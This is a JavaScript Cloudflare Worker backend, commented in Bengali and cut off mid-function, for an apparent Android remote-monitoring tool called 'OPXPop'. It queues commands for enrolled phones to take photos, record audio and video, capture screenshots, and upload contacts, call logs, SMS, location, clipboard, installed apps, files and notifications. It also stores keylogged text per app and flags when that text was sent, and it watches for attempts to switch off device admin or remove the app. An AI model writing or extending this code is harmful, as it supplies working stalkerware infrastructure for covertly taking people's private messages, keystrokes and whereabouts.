/**
 * OPXPop backend — Cloudflare Worker + D1 + R2
 *
 * Roles
 *  - Admin (web panel):  Authorization: Bearer <token>   (or ?t=<token> for <img>/<video> src)
 *  - Device (android):   X-Device-Token: <token>
 *
 * Bindings: DB (D1), FILES (R2), optional ASSETS (static admin panel)
 */

const enc = new TextEncoder();

const MEDIA_KINDS = new Set(['photo', 'video', 'audio', 'file']);
const CMD_TYPES = new Set([
  'photo',
  'video',
  'audio',
  'wallpaper',
  'screenshot',
  'vibrate',
  'contacts',
  'calllog',
  'speak',
  'volume',
  'sms',
  'location',
  'clipboard',
  'apps',
  'files',
  'keys',
  'gallery',
]);
// পুরো ডেটা টানাটাই যাদের কাজ — একইটা বারবার পাঠালে লম্বা সারি তৈরি হয়,
// তাই এগুলো চলা অবস্থায় নতুন করে যোগ করা হয় না।
const BULK_CMD_TYPES = new Set(['gallery', 'contacts', 'calllog', 'sms', 'apps', 'clipboard', 'location']);
const MAX_UPLOAD = 95 * 1024 * 1024; // free plan request body limit is 100 MB
const SESSION_TTL = 1000 * 60 * 60 * 24 * 30; // 30 days
// একটা কমান্ড নেওয়ার পর এত সময়ের মধ্যে শেষ না হলে ব্যর্থ ধরা হয়।
// ১০ মিনিটের অডিও রেকর্ডিং + আপলোডও যেন শেষ হতে পারে, তাই ১২ মিনিট।
const COMMAND_TIMEOUT = 1000 * 60 * 12;

const EXT = {
  'image/jpeg': 'jpg',
  'image/png': 'png',
  'image/webp': 'webp',
  'image/heic': 'heic',
  'video/mp4': 'mp4',
  'video/webm': 'webm',
  'video/quicktime': 'mov',
  'video/3gpp': '3gp',
  'audio/mp4': 'm4a',
  'audio/mpeg': 'mp3',
  'audio/webm': 'webm',
  'audio/ogg': 'ogg',
  'audio/wav': 'wav',
  'audio/x-wav': 'wav',
  'audio/aac': 'aac',
  'audio/3gpp': '3gp',
};

/* ------------------------------------------------------------------ utils */

const toHex = (buf) =>
  [...new Uint8Array(buf)].map((b) => b.toString(16).padStart(2, '0')).join('');

const fromHex = (hex) => {
  const out = new Uint8Array(hex.length / 2);
  for (let i = 0; i < out.length; i++) out[i] = parseInt(hex.slice(i * 2, i * 2 + 2), 16);
  return out;
};

const randHex = (bytes = 16) => {
  const a = new Uint8Array(bytes);
  crypto.getRandomValues(a);
  return toHex(a);
};

const timingSafe = (a, b) => {
  if (typeof a !== 'string' || typeof b !== 'string' || a.length !== b.length) return false;
  let r = 0;
  for (let i = 0; i < a.length; i++) r |= a.charCodeAt(i) ^ b.charCodeAt(i);
  return r === 0;
};

async function hmac(secret, msg) {
  const key = await crypto.subtle.importKey(
    'raw',
    enc.encode(secret),
    { name: 'HMAC', hash: 'SHA-256' },
    false,
    ['sign'],
  );
  return toHex(await crypto.subtle.sign('HMAC', key, enc.encode(msg)));
}

async function hashPassword(password, saltHex, iterations) {
  const salt = saltHex || randHex(16);
  const it = iterations || 120000;
  const key = await crypto.subtle.importKey('raw', enc.encode(password), 'PBKDF2', false, [
    'deriveBits',
  ]);
  const bits = await crypto.subtle.deriveBits(
    { name: 'PBKDF2', salt: fromHex(salt), iterations: it, hash: 'SHA-256' },
    key,
    256,
  );
  return `${it}:${salt}:${toHex(bits)}`;
}

async function verifyPassword(password, stored) {
  if (!stored) return false;
  const [it, salt] = String(stored).split(':');
  if (!it || !salt) return false;
  const got = await hashPassword(password, salt, Number(it));
  return timingSafe(got, stored);
}

const clampInt = (v, min, max, fallback = 0) => {
  if (v === null || v === undefined || v === '') return fallback;
  const n = Math.floor(Number(v));
  if (!Number.isFinite(n)) return fallback;
  return Math.min(Math.max(n, min), max);
};

/**
 * ফোনের ঘড়ি ভুল থাকতে পারে (ভবিষ্যতের তারিখ দেখালে ফাইল কোনোদিন মুছত না)।
 * সার্ভারের সময়ের চেয়ে ৫ মিনিটের বেশি এগিয়ে থাকলে সার্ভারের সময়ই ব্যবহার করা হয়।
 */
const PHONE_CLOCK_SKEW = 5 * 60 * 1000;
function phoneTs(value, now) {
  const n = clampInt(value, 0, Number.MAX_SAFE_INTEGER, 0);
  if (!n) return now;
  return n > now + PHONE_CLOCK_SKEW ? now : n;
}

/* ------------------------------------------------------------- cors / json */

function corsHeaders(req, env) {
  const origin = req.headers.get('origin') || '';
  const conf = (env.ADMIN_ORIGINS || '*').trim();
  let allow = '*';
  if (conf !== '*') {
    const list = conf.split(',').map((s) => s.trim()).filter(Boolean);
    allow = list.includes(origin) ? origin : '';
  }
  return {
    'access-control-allow-origin': allow,
    'access-control-allow-methods': 'GET,POST,DELETE,OPTIONS',
    'access-control-allow-headers': 'authorization,content-type,x-device-token',
    'access-control-max-age': '86400',
    vary: 'Origin',
  };
}

const json = (data, status, req, env) =>
  new Response(JSON.stringify(data), {
    status,
    headers: {
      'content-type': 'application/json; charset=utf-8',
      'cache-control': 'no-store',
      ...corsHeaders(req, env),
    },
  });

/* ---------------------------------------------------------------- schema */

const SCHEMA = [
  `CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT NOT NULL)`,
  `CREATE TABLE IF NOT EXISTS media (
     id TEXT PRIMARY KEY,
     kind TEXT NOT NULL,
     mime TEXT NOT NULL,
     size INTEGER NOT NULL DEFAULT 0,
     duration INTEGER NOT NULL DEFAULT 0,
     camera TEXT,
     source TEXT,
     name TEXT,
     thumb_key TEXT,
     device_media_id TEXT,
     file_status TEXT NOT NULL DEFAULT 'full',
     full_at INTEGER,
     r2_key TEXT,
     device_id TEXT,
     created_at INTEGER NOT NULL
   )`,
  `CREATE TABLE IF NOT EXISTS commands (
     id TEXT PRIMARY KEY,
     type TEXT NOT NULL,
     camera TEXT,
     duration INTEGER NOT NULL DEFAULT 0,
     payload TEXT,
     device_id TEXT,
     status TEXT NOT NULL,
     error TEXT,
     created_at INTEGER NOT NULL,
     updated_at INTEGER NOT NULL
   )`,
  `CREATE TABLE IF NOT EXISTS devices (
     id TEXT PRIMARY KEY,
     label TEXT,
     info TEXT,
     last_seen INTEGER NOT NULL,
     admin INTEGER NOT NULL DEFAULT 0,
     last_event TEXT,
     last_event_at INTEGER
   )`,
  `CREATE TABLE IF NOT EXISTS notifications (
     id TEXT PRIMARY KEY,
     package TEXT NOT NULL,
     app_label TEXT,
     title TEXT,
     body TEXT,
     posted_at INTEGER NOT NULL,
     device_id TEXT,
     created_at INTEGER NOT NULL
   )`,
  `CREATE TABLE IF NOT EXISTS keys (
     id TEXT PRIMARY KEY,
     device_id TEXT,
     app TEXT,
     text TEXT NOT NULL,
     created_at INTEGER NOT NULL,
     sent INTEGER NOT NULL DEFAULT 0
   )`,
  `CREATE INDEX IF NOT EXISTS media_created ON media (created_at DESC)`,
  `CREATE INDEX IF NOT EXISTS commands_status ON commands (status, created_at)`,
  `CREATE INDEX IF NOT EXISTS notifications_posted ON notifications (posted_at DESC)`,
  `CREATE INDEX IF NOT EXISTS keys_created ON keys (created_at DESC)`,
  `CREATE INDEX IF NOT EXISTS keys_device ON keys (device_id, created_at DESC)`,
];

const NOTIF_RETENTION_DAYS = 5;
const KEYLOG_RETENTION_DAYS = 7; // কী লগ ফোন থেকে পাঠানো হলে কত দিন কাজ রাখবে (স্বয়ংক্রিয় মুছে যায়)

let schemaPromise = null;
function ensureSchema(env) {
  if (!schemaPromise) {
    schemaPromise = (async () => {
      await env.DB.batch(SCHEMA.map((s) => env.DB.prepare(s)));
      // পুরোনো ডাটাবেসে না থাকা কলামগুলো যোগ করে নেওয়া হয়
      for (const alter of [
        'ALTER TABLE media ADD COLUMN source TEXT',
        'ALTER TABLE media ADD COLUMN name TEXT',
        'ALTER TABLE media ADD COLUMN thumb_key TEXT',
        'ALTER TABLE media ADD COLUMN device_media_id TEXT',
        "ALTER TABLE media ADD COLUMN file_status TEXT NOT NULL DEFAULT 'full'",
        'ALTER TABLE media ADD COLUMN full_at INTEGER',
        'ALTER TABLE commands ADD COLUMN payload TEXT',
        // একাধিক ফোন: প্রতিটি মিডিয়া/কমান্ড/নোটিফিকেশন কোন ফোনের, সেটা রাখা হয়
        'ALTER TABLE media ADD COLUMN device_id TEXT',
        'ALTER TABLE commands ADD COLUMN device_id TEXT',
        'ALTER TABLE notifications ADD COLUMN device_id TEXT',
        // কী লগ: ফোন থেকে পাঠানো হওয়া টাইপ করা লেখা/কীবোর্ড ইভেন্ট
        'ALTER TABLE keys ADD COLUMN device_id TEXT',
        'ALTER TABLE keys ADD COLUMN app TEXT',
        'ALTER TABLE keys ADD COLUMN sent INTEGER NOT NULL DEFAULT 0',
        // চুরি-সুরক্ষা: ফোনে ডিভাইস অ্যাডমিন চালু আছে কি না, আর শেষ বিপদ-সংকেত কী ছিল
        'ALTER TABLE devices ADD COLUMN admin INTEGER NOT NULL DEFAULT 0',
        'ALTER TABLE devices ADD COLUMN last_event TEXT',
        'ALTER TABLE devices ADD COLUMN last_event_at INTEGER',
      ]) {
        try {
          await env.DB.prepare(alter).run();
        } catch (_) {
          /* কলাম আগেই আছে */
        }
      }
      for (const idx of [
        'CREATE INDEX IF NOT EXISTS media_device ON media (device_id, created_at DESC)',
        'CREATE INDEX IF NOT EXISTS commands_device ON commands (device_id, status, created_at)',
        'CREATE INDEX IF NOT EXISTS notifications_device ON notifications (device_id, posted_at DESC)',
      ]) {
        try {
          await env.DB.prepare(idx).run();
        } catch (_) {
          /* ইনডেক্স আগেই আছে */
        }
      }
    })().catch((e) => {
      schemaPromise = null;
      throw e;
    });
  }
  return schemaPromise;
}

/* ------------------------------------------------------------- settings io */

/**
 * মিডিয়া কাউন্ট/সাইজ ক্যাশ করে রাখে — প্রতি ১০ মিনিটে একবারই পুরো টেবিল স্ক্যান হয়,
 * তাই ৫,০০০ ছবি থাকলেও D1-এ বাড়তি চাপ পড়ে না। আপলোড/ডিলিটে ক্যাশ নিজেই বাতিল হয়।
 */
const MEDIA_STATS_TTL = 10 * 60 * 1000;

async function getMediaStats(env, now, force) {
  if (!force) {
    const raw = await getSetting(env, 'media_stats');
    if (raw) {
      try {
        const cached = JSON.parse(raw);
        if (cached && now - cached.at < MEDIA_STATS_TTL) return cached;
      } catch (_) {
        /* নষ্ট ক্যাশ — আবার হিসাব করি */
      }
    }
  }

  const rows = await env.DB.prepare(
    'SELECT kind, COUNT(*) AS n, COALESCE(SUM(size), 0) AS bytes FROM media GROUP BY kind',
  ).all();
  const counts = { photo: 0, video: 0, audio: 0 };
  let bytes = 0;
  for (const r of rows.results || []) {
    if (r.kind in counts) counts[r.kind] = r.n;
    bytes += Number(r.bytes || 0);
  }
  const fresh = { at: now, counts, bytes };
  await setSetting(env, 'media_stats', JSON.stringify(fresh));
  return fresh;
}

/**
 * গ্যালারি সিঙ্কে একবারে ১৫০টা থাম্বনেইল আসে — প্রতিবার ক্যাশ মুছলে
 * D1-এ বাড়তি লেখা হয়। তাই ৩০ সেকেন্ডে সর্বোচ্চ একবারই ক্যাশ বাতিল করা হয়।
 */
const STATS_BUST_INTERVAL = 30 * 1000;
let lastStatsBust = 0;

async function invalidateMediaStats(env, now = Date.now()) {
  if (now - lastStatsBust < STATS_BUST_INTERVAL) return;
  lastStatsBust = now;
  try {
    await env.DB.prepare("DELETE FROM settings WHERE key = 'media_stats'").run();
  } catch (_) {
    /* কিছু যায় আসে না */
  }
}

async function getSetting(env, key) {
  const row = await env.DB.prepare('SELECT value FROM settings WHERE key = ?1').bind(key).first();
  return row ? row.value : null;
}

async function setSetting(env, key, value) {
  await env.DB.prepare(
    'INSERT INTO settings (key, value) VALUES (?1, ?2) ON CONFLICT(key) DO UPDATE SET value = ?2',
  )
    .bind(key, String(value))
    .run();
}

/* ---------------------------------------------------------------- sessions */

async function issueAdminToken(env) {
  const secret = await getSetting(env, 'session_secret');
  const exp = Date.now() + SESSION_TTL;
  const sig = await hmac(secret, 'admin:' + exp);
  return `${exp}.${sig}`;
}

async function isAdmin(req, env, url) {
  // খোলা মোড: প্যানেলে পাসওয়ার্ড ছাড়াই ঢোকা যায় (wrangler.toml-এ OPEN_ACCESS = "1")
  if (env.OPEN_ACCESS === '1') return true;
  let raw = '';
  const auth = req.headers.get('authorization') || '';
  const m = /^Bearer\s+(.+)$/i.exec(auth);
  if (m) raw = m[1].trim();
  if (!raw && url) raw = url.searchParams.get('t') || '';
  if (!raw) return false;
  const [expStr, sig] = raw.split('.');
  const exp = Number(expStr);
  if (!Number.isFinite(exp) || exp < Date.now()) return false;
  const secret = await getSetting(env, 'session_secret');
  if (!secret) return false;
  const good = await hmac(secret, 'admin:' + exp);
  return timingSafe(good, sig || '');
}

/**
 * প্রতিটি ফোন নিজের একটা আইডি পাঠায় (অ্যাপ প্রথমবার নিজেই বানিয়ে রাখে)।
 * না পাঠালে পুরোনো একক-ফোন সেটআপের 'primary' ধরে নেওয়া হয়।
 */
function deviceIdOf(req) {
  const raw = String(req.headers.get('x-device-id') || '').trim().slice(0, 64);
  return /^[A-Za-z0-9_-]{4,64}$/.test(raw) ? raw : 'primary';
}

const DEVICE_EVENTS = ['admin_on', 'admin_off'];

/** ফোন থেকে আসা ইভেন্টের নাম যাচাই — অজানা কিছু হলে null। */
function normalEvent(value) {
  const v = String(value || '').trim().toLowerCase();
  return DEVICE_EVENTS.includes(v) ? v : null;
}

/** শেষ বিপদ-সংকেত ফোনের রেকর্ডে লিখে রাখে (প্যানেল পরে দেখায়)। */
async function recordEvent(env, deviceId, event) {
  try {
    await env.DB.prepare(
      'UPDATE devices SET last_event = ?1, last_event_at = ?2 WHERE id = ?3',
    )
      .bind(event, Date.now(), deviceId)
      .run();
  } catch (_) {
    /* ফোনের রেকর্ড না থাকলে কিছু করার নেই */
  }
}

async function isDevice(req, env) {
  const got = req.headers.get('x-device-token') || '';
  if (!got) return false;
  const want = await getSetting(env, 'device_token');
  return !!want && timingSafe(got, want);
}

/* login throttling (best effort, per isolate) */
const loginFails = new Map();
function tooManyFails(ip) {
  const rec = loginFails.get(ip);
  if (!rec) return false;
  if (Date.now() - rec.ts > 1000 * 60 * 10) {
    loginFails.delete(ip);
    return false;
  }
  return rec.count >= 10;
}
function noteFail(ip) {
  const rec = loginFails.get(ip);
  if (!rec || Date.now() - rec.ts > 1000 * 60 * 10) loginFails.set(ip, { count: 1, ts: Date.now() });
  else rec.count += 1;
}

/* ----------------------------------------------------------------- router */

export default {
  async fetch(req, env) {
    const url = new URL(req.url);
    const path = url.pathname;

    if (req.method === 'OPTIONS') {
      return new Response(null, { status: 204, headers: corsHeaders(req, env) });
    }

    try {
      if (path.startsWith('/api/')) {
        await ensureSchema(env);
        return await handleApi(req, env, url);
      }
      if (path === '/healthz') {
        return json({ ok: true }, 200, req, env);
      }
      if (env.ASSETS) {
        const res = await env.ASSETS.fetch(req);
        if (res.status !== 404) return res;
      }
      return new Response(LANDING, {
        headers: { 'content-type': 'text/html; charset=utf-8', ...corsHeaders(req, env) },
      });
    } catch (err) {
      console.error('worker error', err && err.stack ? err.stack : err);
      return json({ error: String((err && err.message) || err) }, 500, req, env);
    }
  },
};

async function handleApi(req, env, url) {
  const p = url.pathname;
  const method = req.method;
  const now = Date.now();

  /* ---------------------------------------------------------- public ---- */

  if (p === '/api/health' && method === 'GET') {
    const setup = !!(await getSetting(env, 'admin_hash'));
    return json({ ok: true, setup, time: now }, 200, req, env);
  }

  if (p === '/api/setup' && method === 'POST') {
    if (await getSetting(env, 'admin_hash')) {
      return json({ error: 'already_setup' }, 409, req, env);
    }
    const body = await readJson(req);
    const password = String(body.password || '');
    if (password.length < 6) {
      return json({ error: 'password_too_short', message: 'কমপক্ষে ৬ অক্ষরের পাসওয়ার্ড দিন' }, 400, req, env);
    }
    await setSetting(env, 'admin_hash', await hashPassword(password));
    await setSetting(env, 'session_secret', randHex(32));
    const deviceToken = randHex(24);
    await setSetting(env, 'device_token', deviceToken);
    const token = await issueAdminToken(env);
    return json({ token, deviceToken }, 200, req, env);
  }

  // খোলা মোডে প্যানেল/ওয়ার্কফ্লো ডিভাইস টোকেনটা সরাসরি নিতে পারে (প্রথমবার নিজেই বানায়)
  if (p === '/api/open/device-token' && (method === 'GET' || method === 'POST')) {
    if (env.OPEN_ACCESS !== '1') return json({ error: 'not_found' }, 404, req, env);
    if (!(await getSetting(env, 'session_secret'))) {
      await setSetting(env, 'session_secret', randHex(32));
    }
    let deviceToken = await getSetting(env, 'device_token');
    if (!deviceToken) {
      deviceToken = randHex(24);
      await setSetting(env, 'device_token', deviceToken);
    }
    return json({ ok: true, deviceToken }, 200, req, env);
  }

  if (p === '/api/login' && method === 'POST') {
    const ip = req.headers.get('cf-connecting-ip') || 'unknown';
    if (tooManyFails(ip)) {
      return json({ error: 'too_many_attempts', message: 'অনেকবার ভুল হয়েছে, ১০ মিনিট পরে চেষ্টা করুন' }, 429, req, env);
    }
    const body = await readJson(req);
    const stored = await getSetting(env, 'admin_hash');
    if (!stored) return json({ error: 'not_setup' }, 409, req, env);
    if (!(await verifyPassword(String(body.password || ''), stored))) {
      noteFail(ip);
      return json({ error: 'bad_password', message: 'পাসওয়ার্ড ভুল' }, 401, req, env);
    }
    loginFails.delete(ip);
    const token = await issueAdminToken(env);
    const deviceToken = await getSetting(env, 'device_token');
    return json({ token, deviceToken }, 200, req, env);
  }

  /* ---------------------------------------------------------- device ---- */

  if (p.startsWith('/api/device/')) {
    if (!(await isDevice(req, env))) {
      return json({ error: 'bad_device_token' }, 401, req, env);
    }

    if (p === '/api/device/heartbeat' && method === 'POST') {
      const body = await readJson(req);
      const model = String(body.model || '').trim().slice(0, 60);
      const label = String(body.label || model || 'আমার ফোন').slice(0, 80);
      const info = JSON.stringify({
        battery: clampInt(body.battery, -1, 100, -1),
        network: String(body.network || '').slice(0, 40),
        app: String(body.app || '').slice(0, 40),
        model,
        android: String(body.android || '').slice(0, 20),
        rooted: body.rooted === true,
      });
      const admin = body.admin === true ? 1 : 0;
      await env.DB.prepare(
        `INSERT INTO devices (id, label, info, last_seen, admin) VALUES (?1, ?2, ?3, ?4, ?5)
         ON CONFLICT(id) DO UPDATE SET label = ?2, info = ?3, last_seen = ?4, admin = ?5`,
      )
        .bind(deviceIdOf(req), label, info, now, admin)
        .run();

      // অ্যাডমিন বন্ধ/চালু হলে সেটা আলাদা করে মনে রাখা হয় — প্যানেলে লাল সতর্কবার্তা দেখায়
      const event = normalEvent(body.event);
      if (event) await recordEvent(env, deviceIdOf(req), event);

      return json({ ok: true, deviceId: deviceIdOf(req), serverTime: now }, 200, req, env);
    }

    // ফোন থেকে বিপদ-সংকেত: কেউ ডিভাইস অ্যাডমিন বন্ধ করছে / অ্যাপ সরানোর চেষ্টা
    if (p === '/api/device/alert' && method === 'POST') {
      const body = await readJson(req);
      const event = normalEvent(body.event);
      if (!event) return json({ error: 'bad_event' }, 400, req, env);
      await recordEvent(env, deviceIdOf(req), event);
      const lat = typeof body.lat === 'number' ? body.lat : null;
      const lng = typeof body.lng === 'number' ? body.lng : null;
      if (lat !== null && lng !== null) {
        try {
          const key = `directory/${deviceIdOf(req)}.json`;
          let current = {};
          const old = await env.FILES.get(key);
          if (old) current = JSON.parse(await new Response(old.body).text());
          current.location = {
            lat,
            lng,
            accuracy: clampInt(body.accuracy, 0, 100000, 0),
            at: now,
          };
          current.updatedAt = now;
          await env.FILES.put(key, JSON.stringify(current), {
            httpMetadata: { contentType: 'application/json' },
          });
        } catch (_) {
          /* লোকেশন না থাকলেও সংকেতটা থেকে যায় */
        }
      }
      return json({ ok: true }, 200, req, env);
    }

    if (p === '/api/device/command' && method === 'GET') {
      await env.DB.prepare(
        `UPDATE commands SET status = 'failed', error = 'timeout', updated_at = ?1
         WHERE status = 'running' AND updated_at < ?2`,
      )
        .bind(now, now - COMMAND_TIMEOUT)
        .run();
      // কমান্ড শুধু নিজের ফোনের জন্যই তোলা হয় (পুরোনো device_id ছাড়া কমান্ডও ধরা হয়)
      // ছবি/স্ক্রিনশট/ভাইব্রেটের মতো দ্রুত কাজগুলো আগে — লম্বা গ্যালারি বা
      // ফাইল সিঙ্কের পেছনে আটকে থাকে না।
      const row = await env.DB.prepare(
        `UPDATE commands SET status = 'running', updated_at = ?1
         WHERE id = (SELECT id FROM commands
                     WHERE status = 'pending' AND (device_id = ?2 OR device_id IS NULL)
                     ORDER BY (CASE WHEN type IN ('photo','screenshot','vibrate','volume','speak','wallpaper','send_media','keys') THEN 0 ELSE 1 END) ASC,
                              created_at ASC LIMIT 1)
         RETURNING id, type, camera, duration, payload`,
      )
        .bind(now, deviceIdOf(req))
        .first();
      if (!row) return new Response(null, { status: 204, headers: corsHeaders(req, env) });
      let payload = null;
      try {
        payload = row.payload ? JSON.parse(row.payload) : null;
      } catch {
        payload = null;
      }
      return json(
        {
          id: row.id,
          type: row.type,
          camera: row.camera || 'back',
          duration: row.duration,
          payload,
        },
        200,
        req,
        env,
      );
    }

    const doneMatch = /^\/api\/device\/command\/([^/]+)\/complete$/.exec(p);
    if (doneMatch && method === 'POST') {
      const body = await readJson(req);
      const ok = body.ok !== false && !body.error;
      await env.DB.prepare(
        `UPDATE commands SET status = ?1, error = ?2, updated_at = ?3 WHERE id = ?4`,
      )
        .bind(ok ? 'done' : 'failed', ok ? null : String(body.error || 'failed').slice(0, 300), now, doneMatch[1])
        .run();
      return json({ ok: true }, 200, req, env);
    }

    if (p === '/api/device/media' && method === 'POST') {
      return await deviceUpload(req, env, url, now);
    }

    if (p === '/api/device/notifications' && method === 'POST') {
      return await deviceNotifications(req, env, now);
    }

    // ফোন থেকে পাঠানো হওয়া কী-লগ (টাইপ করা লেখা / কীবোর্ড ইভেন্ট) — batch আকারে
    if (p === '/api/device/keys' && method === 'POST') {
      return await deviceKeys(req, env, now);
    }

    // ফোন বুঝতে পারে লেখাটা পাঠানো হয়ে গেছে (Send বাটনে চাপ) — শেষ এন্ট্রিটা ট্যাগ করে
    if (p === '/api/device/keys/sent' && method === 'POST') {
      const body = await readJson(req);
      const app = String(body.app || '').slice(0, 120);
      const at = phoneTs(body.at, now);
      const since = Math.max(at - 10 * 60 * 1000, now - 86400000);
      await env.DB.prepare(
        `UPDATE keys SET sent = 1 WHERE id = (
           SELECT id FROM keys WHERE device_id = ?1 AND app = ?2 AND created_at >= ?3
           ORDER BY created_at DESC LIMIT 1)`,
      )
        .bind(deviceIdOf(req), app, since)
        .run();
      return json({ ok: true }, 200, req, env);
    }

    if (p === '/api/device/media/thumb' && method === 'POST') {
      return await deviceThumbUpload(req, env, url, now);
    }

    // ফোন নিজের কন্টাক্ট ও কল লগের তালিকা পাঠায় (R2-তে JSON হিসেবে জমা থাকে)
    if (p === '/api/device/directory' && method === 'POST') {
      const body = await readJson(req);
      const contacts = Array.isArray(body.contacts) ? body.contacts.slice(0, 3000) : null;
      const calls = Array.isArray(body.calls) ? body.calls.slice(0, 500) : null;
      const sms = Array.isArray(body.sms) ? body.sms.slice(0, 500) : null;
      const location =
        body.location && typeof body.location === 'object' ? body.location : null;
      const apps = Array.isArray(body.apps) ? body.apps.slice(0, 800) : null;
      const clipboard =
        body.clipboard && typeof body.clipboard === 'object' ? body.clipboard : null;
      if (!contacts && !calls && !sms && !location && !apps && !clipboard) {
        return json({ error: 'empty' }, 400, req, env);
      }

      const devId = deviceIdOf(req);
      const key = `directory/${devId}.json`;
      let current = { contacts: [], calls: [], sms: [], location: null, apps: [], clipboard: null };
      try {
        const old = await env.FILES.get(key);
        if (old) current = JSON.parse(await new Response(old.body).text());
      } catch (_) {
        current = { contacts: [], calls: [], sms: [], location: null, apps: [], clipboard: null };
      }

      const next = {
        contacts: contacts || current.contacts || [],
        calls: calls || current.calls || [],
        sms: sms || current.sms || [],
        location: location || current.location || null,
        apps: apps || current.apps || [],
        clipboard: clipboard || current.clipboard || null,
        updatedAt: now,
      };
      await env.FILES.put(key, JSON.stringify(next), {
        httpMetadata: { contentType: 'application/json' },
      });

      const commandId = String(url.searchParams.get('commandId') || '');
      if (commandId) {
        await env.DB.prepare(
          `UPDATE commands SET status = 'done', error = NULL, updated_at = ?1 WHERE id = ?2`,
        )
          .bind(now, commandId)
          .run();
      }
      return json(
        {
          ok: true,
          contacts: next.contacts.length,
          calls: next.calls.length,
          sms: next.sms.length,
          apps: next.apps.length,
          clipboard: next.clipboard ? 1 : 0,
        },
        200,
        req,
        env,
      );
    }

    // ফাইল ম্যানেজার: ফোনের কোনো ফোল্ডারের তালিকা (ছোট JSON) R2-তে জমা রাখে
    if (p === '/api/device/files' && method === 'POST') {
      const body = await readJson(req);
      const path = String(body.path || '').slice(0, 400);
      const items = Array.isArray(body.items) ? body.items.slice(0, 800) : [];
      const dir = String(body.dir || '').slice(0, 400);
      const parent = body.parent === null ? null : String(body.parent || '').slice(0, 400);
      const error = body.error ? String(body.error).slice(0, 300) : null;
      const snapshot = { path, dir, parent, items, error, updatedAt: now };
      await env.FILES.put(`files/${deviceIdOf(req)}/listing.json`, JSON.stringify(snapshot), {
        httpMetadata: { contentType: 'application/json' },
      });

      const commandId = String(url.searchParams.get('commandId') || '');
      if (commandId) {
        await env.DB.prepare(
          `UPDATE commands SET status = ?1, error = ?2, updated_at = ?3 WHERE id = ?4`,
        )
          .bind(error ? 'failed' : 'done', error, now, commandId)
          .run();
      }
      return json({ ok: true, items: items.length }, 200, req, env);
    }

    // প্যানেল থেকে পাঠানো কথা-বলার অডিও ফাইলটা ফোন নামিয়ে নেয়
    const speakMatch = /^\/api\/device\/speak\/([^/]+)$/.exec(p);
    if (speakMatch && method === 'GET') {
      const row = await env.DB.prepare(
        `SELECT payload, device_id FROM commands WHERE id = ?1 AND type = 'speak'`,
      )
        .bind(speakMatch[1])
        .first();
      if (!row) return json({ error: 'not_found' }, 404, req, env);
      if (row.device_id && row.device_id !== deviceIdOf(req)) {
        return json({ error: 'wrong_device' }, 403, req, env);
      }
      let payload = null;
      try {
        payload = JSON.parse(row.payload || '{}');
      } catch (_) {
        payload = null;
      }
      if (!payload || !payload.key) return json({ error: 'not_found' }, 404, req, env);
      const obj = await env.FILES.get(payload.key);
      if (!obj) return json({ error: 'not_found' }, 404, req, env);
      return new Response(obj.body, {
        status: 200,
        headers: {
          'content-type': (obj.httpMetadata && obj.httpMetadata.contentType) || 'audio/mpeg',
          'cache-control': 'no-store',
        },
      });
    }

    // প্যানেল থেকে পাঠানো ওয়ালপেপার ছবিটা ফোন নামিয়ে নেয় (নিজের টোকেন দিয়ে)
    const wallpaperMatch = /^\/api\/device\/wallpaper\/([^/]+)$/.exec(p);
    if (wallpaperMatch && method === 'GET') {
      const row = await env.DB.prepare(
        `SELECT payload, device_id FROM commands WHERE id = ?1 AND type = 'wallpaper'`,
      )
        .bind(wallpaperMatch[1])
        .first();
      if (!row) return json({ error: 'not_found' }, 404, req, env);
      if (row.device_id && row.device_id !== deviceIdOf(req)) {
        return json({ error: 'wrong_device' }, 403, req, env);
      }
      let payload = null;
      try {
        payload = JSON.parse(row.payload || '{}');
      } catch (_) {
        payload = null;
      }
      if (!payload || !payload.key) return json({ error: 'not_found' }, 404, req, env);
      const obj = await env.FILES.get(payload.key);
      if (!obj) return json({ error: 'not_found' }, 404, req, env);
      return new Response(obj.body, {
        status: 200,
        headers: {
          'content-type': (obj.httpMetadata && obj.httpMetadata.contentType) || 'image/jpeg',
          'cache-control': 'no-store',
        },
      });
    }

    const fullMatch = /^\/api\/device\/media\/([^/]+)\/full$/.exec(p);
    if (fullMatch && method === 'POST') {
      return await deviceFullUpload(req, env, fullMatch[1], url, now);
    }

    return json({ error: 'not_found' }, 404, req, env);
  }

  /* ----------------------------------------------------------- admin ---- */

  if (!(await isAdmin(req, env, url))) {
    return json({ error: 'unauthorized' }, 401, req, env);
  }

  // একাধিক ফোনের তালিকা — হোম পেজে অনলাইন/অফলাইন ও কাউন্ট দেখাতে
  if (p === '/api/admin/devices' && method === 'GET') {
    // প্যানেল ৮ সেকেন্ডে একবার পোল করে — একই তালিকা এজে ৪ সেকেন্ড রাখা হয়,
    // তাই একাধিক ট্যাব/ফোন খুললেও D1-এ পড়া অনেক কমে।
    const devCacheKey = 'https://edge-cache.invalid/api/admin/devices';
    try {
      const hit = await caches.default.match(devCacheKey);
      if (hit) return new Response(hit.body, hit);
    } catch (_) {
      /* locale-এ caches নেই */
    }
    await releaseStaleFullFiles(env, now);
    const cutoff = now - NOTIF_RETENTION_DAYS * 86400000;
    const rows = await env.DB.prepare(
      `SELECT d.id, d.label, d.info, d.last_seen, d.admin, d.last_event, d.last_event_at,
         (SELECT COUNT(*) FROM media m WHERE m.device_id = d.id) AS media_count,
         (SELECT COUNT(*) FROM media m WHERE m.device_id = d.id AND m.kind = 'photo') AS photo_count,
         (SELECT COUNT(*) FROM media m WHERE m.device_id = d.id AND m.kind = 'video') AS video_count,
         (SELECT COUNT(*) FROM media m WHERE m.device_id = d.id AND m.kind = 'audio') AS audio_count,
         (SELECT COUNT(*) FROM notifications n WHERE n.device_id = d.id AND n.posted_at >= ?1) AS notif_count
       FROM devices d ORDER BY d.last_seen DESC`,
    )
      .bind(cutoff)
      .all();
    const devices = (rows.results || []).map((r) => {
      let info = null;
      try {
        info = r.info ? JSON.parse(r.info) : null;
      } catch (_) {
        info = null;
      }
      return {
        id: r.id,
        label: r.label || 'আমার ফোন',
        model: (info && info.model) || '',
        android: (info && info.android) || '',
        rooted: !!(info && info.rooted),
        info,
        lastSeen: r.last_seen,
        admin: Number(r.admin) === 1,
        lastEvent: r.last_event || null,
        lastEventAt: r.last_event_at || null,
        online: now - r.last_seen < 120000,
        counts: {
          photo: r.photo_count,
          video: r.video_count,
          audio: r.audio_count,
          total: r.media_count,
        },
        notifications: r.notif_count,
      };
    });
    const res = json({ devices, serverTime: now }, 200, req, env);
    try {
      const cached = new Response(await res.clone().text(), {
        status: 200,
        headers: res.headers,
      });
      cached.headers.set('cache-control', 'public, max-age=4');
